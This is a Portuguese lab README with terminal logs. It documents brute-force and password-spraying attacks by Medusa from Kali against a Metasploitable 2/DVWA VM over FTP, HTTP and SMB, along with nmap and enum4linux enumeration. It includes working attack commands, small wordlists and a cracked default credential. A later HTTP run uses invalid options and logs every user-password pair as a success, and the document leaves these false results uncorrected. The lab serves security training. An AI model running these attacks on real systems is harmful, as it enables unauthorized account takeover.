# Projeto: Ataques de Força Bruta com Kali + Medusa

## Descrição
Laboratório de demonstração de ataques de força bruta e password spraying usando **Medusa** em ambiente controlado (Kali Linux atacando Metasploitable 2 / DVWA). O objetivo é entender vetores (FTP, Web/DVWA, SMB), registrar comandos/resultados, e propor medidas de mitigação.

> **Aviso legal:** Execute este projeto **apenas** em VMs/ambientes autorizados. Qualquer uso em infraestruturas de terceiros sem permissão é ilegal.

## Sumário
- Ambiente
- Ferramentas
- Wordlists
- Scripts
- Comandos executados
- Evidências (logs / prints)
- Recomendações de mitigação
- Como reproduzir
- Conclusão

## Ambiente
- Kali Linux (atacante) — ex.: 192.168.56.101
- Metasploitable 2 / DVWA (alvo) — ex.: 192.168.56.101 (ajuste conforme seu cenário)
- VirtualBox: rede Host-only / Internal Network

## Ferramentas usadas
- medusa, nmap, enum4linux, smbclient, curl, ftp, script

## Estrutura do repositório sugerida


[200~/ (raiz)
├─ README.md
├─ scripts/
├─ wordlists/
├─ logs/
└─ images/
>>
## Comandos-chave (resumo)
- `nmap -sV -p 21,22,80,139,445 192.168.56.101 -oN logs/nmap_services.txt`
- `medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 6 -O logs/medusa_ftp_results.txt`
- `medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M http_form -m "username:password:/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -t 6 -O logs/medusa_dvwa_http.txt`
- `enum4linux -a 192.168.56.101 | tee logs/enum4_output.txt`
- `medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2 -T 50 -O logs/medusa_smb_results.txt`

## Recomendações de mitigação
- Política de senhas fortes, lockout, MFA, usar FTPS/SFTP, proteção de formulários (CSRF, rate limit, CAPTCHA), monitoramento e segmentação de rede.

## Como reproduzir (rápido)
1. Subir VMs Kali + Metasploitable/DVWA em Host-only.
2. Copiar wordlists e scripts.
3. `chmod +x scripts/*.sh`
4. Executar `./scripts/run_ftp.sh`, `./scripts/run_http_dvwa.sh`, `./scripts/run_smb.sh`.
5. Verificar `logs/*` e capturar prints.

## Conclusão
Descreva aqui seus achados (credenciais válidas, impacto, mitigação aplicada) e próximos passos.
nmap -sV -p 21,22,80,139,445 192.168.56.101 -oN logs/nmap_services.txt

Starting Nmap 7.95 ( https://nmap.org ) at 2025-10-29 23:39 -03
Nmap scan report for 192.168.56.101
Host is up (0.00040s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:75:52:9B (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.38 seconds
 ftp 192.168.56.101

Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): ^[[F^[[B^[[6~
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed
ftp> q
?Ambiguous command.
ftp> quit
221 Goodbye.
echo -e "user\nmsfadmin\nadmin\nroot"> users.txt
                                                                                                                                                                      
┌──(kali㉿kali)-[~/projeto-medusa]
└─$ echo -e "123456\npassword\nqwerty\nmsfadmin"> pass.txt
                                                                                                                                                                      
┌──(kali㉿kali)-[~/projeto-medusa]
└─$ medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
Medusa v2.3_rc1 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: qwerty (2 of 4 complete)
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: msfadmin (1 of 4 complete)
2025-10-29 23:49:45 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: msfadmin (3 of 4 complete)
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: password (4 of 4 complete)
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: password (2 of 4 complete)
2025-10-29 23:49:45 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: 123456 (3 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: qwerty (4 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 3 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 3 complete) Password: password (2 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 3 complete) Password: msfadmin (3 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 4 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:49:47 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (4 of 4 complete)
2025-10-29 23:49:50 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 4 complete) Password: password (2 of 4 complete)
2025-10-29 23:49:50 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 4 complete) Password: qwerty (3 of 4 complete)
2025-10-29 23:49:50 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 4 complete) Password: msfadmin (4 of 4 complete)
ftp 192.168.56.101                                                                                              

Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> 
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^&Login=Login' \
-m 'FAIL=Login failed' -t 6
Medusa v2.3_rc1 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: PAGE.
WARNING: WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FAIL=Login failed.
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: 123456 [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: password (2 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: password [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 3 complete) Password: msfadmin (3 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: msfadmin [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 4 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: 123456 [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 5 complete) Password: password (2 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: password [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 6 complete) Password: qwerty (3 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: qwerty [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 7 complete) Password: password (1 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 8 complete) Password: 123456 (2 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: 123456 [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 9 complete) Password: qwerty (4 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: qwerty [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 10 complete) Password: qwerty (3 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: qwerty [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 12 complete) Password: msfadmin (4 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: msfadmin [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 13 complete) Password: 123456 (1 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: 123456 [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 14 complete) Password: password (2 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: password [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 15 complete) Password: msfadmin (3 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: msfadmin [SUCCESS]
2025-10-29 23:54:51 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 16 complete) Password: qwerty (4 of 4 complete)
2025-10-29 23:54:51 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: qwerty [SUCCESS]
 enum4linux -a 192.168.56.101 | tee enum4_output.txt
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Wed Oct 29 23:56:07 2025

 =========================================( Target Information )=========================================
                                                                                                                                                                      
Target ........... 192.168.56.101                                                                                                                                     
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


 ===========================( Enumerating Workgroup/Domain on 192.168.56.101 )===========================
                                                                                                                                                                      
                                                                                                                                                                      
[+] Got domain/workgroup name: WORKGROUP                                                                                                                              
                                                                                                                                                                      
                                                                                                                                                                      
 ===============================( Nbtstat Information for 192.168.56.101 )===============================
                                                                                                                                                                      
Looking up status of 192.168.56.101                                                                                                                                   
        METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
        METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
        METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

 ==================================( Session Check on 192.168.56.101 )==================================
                                                                                                                                                                      
                                                                                                                                                                      
[+] Server 192.168.56.101 allows sessions using username '', password ''                                                                                              
                                                                                                                                                                      
                                                                                                                                                                      
 ===============================( Getting domain SID for 192.168.56.101 )===============================
                                                                                                                                                                      
Domain Name: WORKGROUP                                                                                                                                                
Domain Sid: (NULL SID)

[+] Can't determine if host is part of domain or part of a workgroup                                                                                                  
                                                                                                                                                                      
                                                                                                                                                                      
 ==================================( OS information on 192.168.56.101 )==================================
                                                                                                                                                                      
                                                                                                                                                                      
[E] Can't get OS info with smbclient                                                                                                                                  
                                                                                                                                                                      
                                                                                                                                                                      
[+] Got OS info for 192.168.56.101 from srvinfo:                                                                                                                      
        METASPLOITABLE Wk Sv PrQ Unx NT SNT metasploitable server (Samba 3.0.20-Debian)                                                                               
        platform_id     :       500
        os version      :       4.9
        server type     :       0x9a03


 ======================================( Users on 192.168.56.101 )======================================
                                                                                                                                                                      
index: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games    Name: games     Desc: (null)                                                                                  
index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody   Name: nobody    Desc: (null)
index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind     Name: (null)    Desc: (null)
index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy    Name: proxy     Desc: (null)
index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog   Name: (null)    Desc: (null)
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data  Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news     Name: news      Desc: (null)
index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,       Desc: (null)
index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin      Name: bin       Desc: (null)
index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail     Name: mail      Desc: (null)
index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd  Name: (null)    Desc: (null)
index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd  Name: (null)    Desc: (null)
index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp     Name: (null)    Desc: (null)
index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon  Name: daemon    Desc: (null)
index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd    Name: (null)    Desc: (null)
index: 0x12 RID: 0x3f4 acb: 0x00000011 Account: man     Name: man       Desc: (null)
index: 0x13 RID: 0x3f6 acb: 0x00000011 Account: lp      Name: lp        Desc: (null)
index: 0x14 RID: 0x4c2 acb: 0x00000011 Account: mysql   Name: MySQL Server,,,   Desc: (null)
index: 0x15 RID: 0x43a acb: 0x00000011 Account: gnats   Name: Gnats Bug-Reporting System (admin)        Desc: (null)
index: 0x16 RID: 0x4b0 acb: 0x00000011 Account: libuuid Name: (null)    Desc: (null)
index: 0x17 RID: 0x42c acb: 0x00000011 Account: backup  Name: backup    Desc: (null)
index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin        Name: msfadmin,,,       Desc: (null)
index: 0x19 RID: 0x4c8 acb: 0x00000011 Account: telnetd Name: (null)    Desc: (null)
index: 0x1a RID: 0x3ee acb: 0x00000011 Account: sys     Name: sys       Desc: (null)
index: 0x1b RID: 0x4b6 acb: 0x00000011 Account: klog    Name: (null)    Desc: (null)
index: 0x1c RID: 0x4bc acb: 0x00000011 Account: postfix Name: (null)    Desc: (null)
index: 0x1d RID: 0xbbc acb: 0x00000011 Account: service Name: ,,,       Desc: (null)
index: 0x1e RID: 0x434 acb: 0x00000011 Account: list    Name: Mailing List Manager      Desc: (null)
index: 0x1f RID: 0x436 acb: 0x00000011 Account: irc     Name: ircd      Desc: (null)
index: 0x20 RID: 0x4be acb: 0x00000011 Account: ftp     Name: (null)    Desc: (null)
index: 0x21 RID: 0x4c4 acb: 0x00000011 Account: tomcat55        Name: (null)    Desc: (null)
index: 0x22 RID: 0x3f0 acb: 0x00000011 Account: sync    Name: sync      Desc: (null)
index: 0x23 RID: 0x3fc acb: 0x00000011 Account: uucp    Name: uucp      Desc: (null)

user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]
user:[uucp] rid:[0x3fc]

 ================================( Share Enumeration on 192.168.56.101 )================================
                                                                                                                                                                      
                                                                                                                                                                      
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE

[+] Attempting to map shares on 192.168.56.101                                                                                                                        
                                                                                                                                                                      
//192.168.56.101/print$ Mapping: DENIED Listing: N/A Writing: N/A                                                                                                     
//192.168.56.101/tmp    Mapping: OK Listing: OK Writing: N/A
//192.168.56.101/opt    Mapping: DENIED Listing: N/A Writing: N/A

[E] Can't understand response:                                                                                                                                        
                                                                                                                                                                      
NT_STATUS_NETWORK_ACCESS_DENIED listing \*                                                                                                                            
//192.168.56.101/IPC$   Mapping: N/A Listing: N/A Writing: N/A
//192.168.56.101/ADMIN$ Mapping: DENIED Listing: N/A Writing: N/A

 ===========================( Password Policy Information for 192.168.56.101 )===========================
                                                                                                                                                                      
                                                                                                                                                                      

[+] Attaching to 192.168.56.101 using a NULL share

[+] Trying protocol 139/SMB...

[+] Found domain(s):

        [+] METASPLOITABLE
        [+] Builtin

[+] Password Info for Domain: METASPLOITABLE

        [+] Minimum password length: 5
        [+] Password history length: None
        [+] Maximum password age: Not Set
        [+] Password Complexity Flags: 000000

                [+] Domain Refuse Password Change: 0
                [+] Domain Password Store Cleartext: 0
                [+] Domain Password Lockout Admins: 0
                [+] Domain Password No Clear Change: 0
                [+] Domain Password No Anon Change: 0
                [+] Domain Password Complex: 0

        [+] Minimum password age: None
        [+] Reset Account Lockout Counter: 30 minutes 
        [+] Locked Account Duration: 30 minutes 
        [+] Account Lockout Threshold: None
        [+] Forced Log off Time: Not Set



[+] Retieved partial password policy with rpcclient:                                                                                                                  
                                                                                                                                                                      
                                                                                                                                                                      
Password Complexity: Disabled                                                                                                                                         
Minimum Password Length: 0


 ======================================( Groups on 192.168.56.101 )======================================
                                                                                                                                                                      
                                                                                                                                                                      
[+] Getting builtin groups:                                                                                                                                           
                                                                                                                                                                      
                                                                                                                                                                      
[+]  Getting builtin group memberships:                                                                                                                               
                                                                                                                                                                      
                                                                                                                                                                      
[+]  Getting local groups:                                                                                                                                            
                                                                                                                                                                      
                                                                                                                                                                      
[+]  Getting local group memberships:                                                                                                                                 
                                                                                                                                                                      
                                                                                                                                                                      
[+]  Getting domain groups:                                                                                                                                           
                                                                                                                                                                      
                                                                                                                                                                      
[+]  Getting domain group memberships:                                                                                                                                
                                                                                                                                                                      
                                                                                                                                                                      
 =================( Users on 192.168.56.101 via RID cycling (RIDS: 500-550,1000-1050) )=================
                                                                                                                                                                      
                                                                                                                                                                      
[I] Found new SID:                                                                                                                                                    
S-1-5-21-1042354039-2475377354-766472396                                                                                                                              

[+] Enumerating users using SID S-1-5-21-1042354039-2475377354-766472396 and logon username '', password ''                                                           
                                                                                                                                                                      
S-1-5-21-1042354039-2475377354-766472396-500 METASPLOITABLE\Administrator (Local User)                                                                                
S-1-5-21-1042354039-2475377354-766472396-501 METASPLOITABLE\nobody (Local User)
S-1-5-21-1042354039-2475377354-766472396-512 METASPLOITABLE\Domain Admins (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-513 METASPLOITABLE\Domain Users (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-514 METASPLOITABLE\Domain Guests (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1000 METASPLOITABLE\root (Local User)
S-1-5-21-1042354039-2475377354-766472396-1001 METASPLOITABLE\root (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1002 METASPLOITABLE\daemon (Local User)
S-1-5-21-1042354039-2475377354-766472396-1003 METASPLOITABLE\daemon (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1004 METASPLOITABLE\bin (Local User)
S-1-5-21-1042354039-2475377354-766472396-1005 METASPLOITABLE\bin (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1006 METASPLOITABLE\sys (Local User)
S-1-5-21-1042354039-2475377354-766472396-1007 METASPLOITABLE\sys (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1008 METASPLOITABLE\sync (Local User)
S-1-5-21-1042354039-2475377354-766472396-1009 METASPLOITABLE\adm (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1010 METASPLOITABLE\games (Local User)
S-1-5-21-1042354039-2475377354-766472396-1011 METASPLOITABLE\tty (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1012 METASPLOITABLE\man (Local User)
S-1-5-21-1042354039-2475377354-766472396-1013 METASPLOITABLE\disk (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1014 METASPLOITABLE\lp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1015 METASPLOITABLE\lp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1016 METASPLOITABLE\mail (Local User)
S-1-5-21-1042354039-2475377354-766472396-1017 METASPLOITABLE\mail (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1018 METASPLOITABLE\news (Local User)
S-1-5-21-1042354039-2475377354-766472396-1019 METASPLOITABLE\news (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1020 METASPLOITABLE\uucp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1021 METASPLOITABLE\uucp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1025 METASPLOITABLE\man (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1026 METASPLOITABLE\proxy (Local User)
S-1-5-21-1042354039-2475377354-766472396-1027 METASPLOITABLE\proxy (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1031 METASPLOITABLE\kmem (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1041 METASPLOITABLE\dialout (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1043 METASPLOITABLE\fax (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1045 METASPLOITABLE\voice (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1049 METASPLOITABLE\cdrom (Domain Group)

 ==============================( Getting printer info for 192.168.56.101 )==============================
                                                                                                                                                                      
No printers returned.                                                                                                                                                 


enum4linux complete on Wed Oct 29 23:56:22 2025

less enum4_output.txt
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Wed Oct 29 23:56:07 2025

ESC[34m =========================================( ESC[0mESC[32mTarget InformationESC[0mESC[34m )=========================================

ESC[0mTarget ........... 192.168.56.101
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


ESC[34m ===========================( ESC[0mESC[32mEnumerating Workgroup/Domain on 192.168.56.101ESC[0mESC[34m )===========================

ESC[0mESC[33m
[+] ESC[0mESC[32mGot domain/workgroup name: WORKGROUP

ESC[0m
ESC[34m ===============================( ESC[0mESC[32mNbtstat Information for 192.168.56.101ESC[0mESC[34m )===============================

ESC[0mLooking up status of 192.168.56.101
        METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
        METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
        METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

ESC[34m ==================================( ESC[0mESC[32mSession Check on 192.168.56.101ESC[0mESC[34m )==================================

ESC[0mESC[33m
[+] ESC[0mESC[32mServer 192.168.56.101 allows sessions using username '', password ''

ESC[0m
ESC[34m ===============================( ESC[0mESC[32mGetting domain SID for 192.168.56.101ESC[0mESC[34m )===============================

ESC[0mDomain Name: WORKGROUP
Domain Sid: (NULL SID)
ESC[33m
[+] ESC[0mESC[32mCan't determine if host is part of domain or part of a workgroup

ESC[0m
ESC[34m ==================================( ESC[0mESC[32mOS information on 192.168.56.101ESC[0mESC[34m )==================================

ESC[0mESC[33m
[E] ESC[0mESC[31mCan't get OS info with smbclient

ESC[0mESC[33m
[+] ESC[0mESC[32mGot OS info for 192.168.56.101 from srvinfo: 
ESC[0m  METASPLOITABLE Wk Sv PrQ Unx NT SNT metasploitable server (Samba 3.0.20-Debian)
        platform_id     :       500
        os version      :       4.9
        server type     :       0x9a03


ESC[34m ======================================( ESC[0mESC[32mUsers on 192.168.56.101ESC[0mESC[34m )======================================

ESC[0mindex: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games      Name: games     Desc: (null)
index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody   Name: nobody    Desc: (null)
index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind     Name: (null)    Desc: (null)
index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy    Name: proxy     Desc: (null)
index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog   Name: (null)    Desc: (null)
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data  Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news     Name: news      Desc: (null)
index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,       Desc: (null)
index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin      Name: bin       Desc: (null)
index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail     Name: mail      Desc: (null)
index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd  Name: (null)    Desc: (null)
index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd  Name: (null)    Desc: (null)
index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp     Name: (null)    Desc: (null)
index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon  Name: daemon    Desc: (null)
index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd    Name: (null)    Desc: (null)
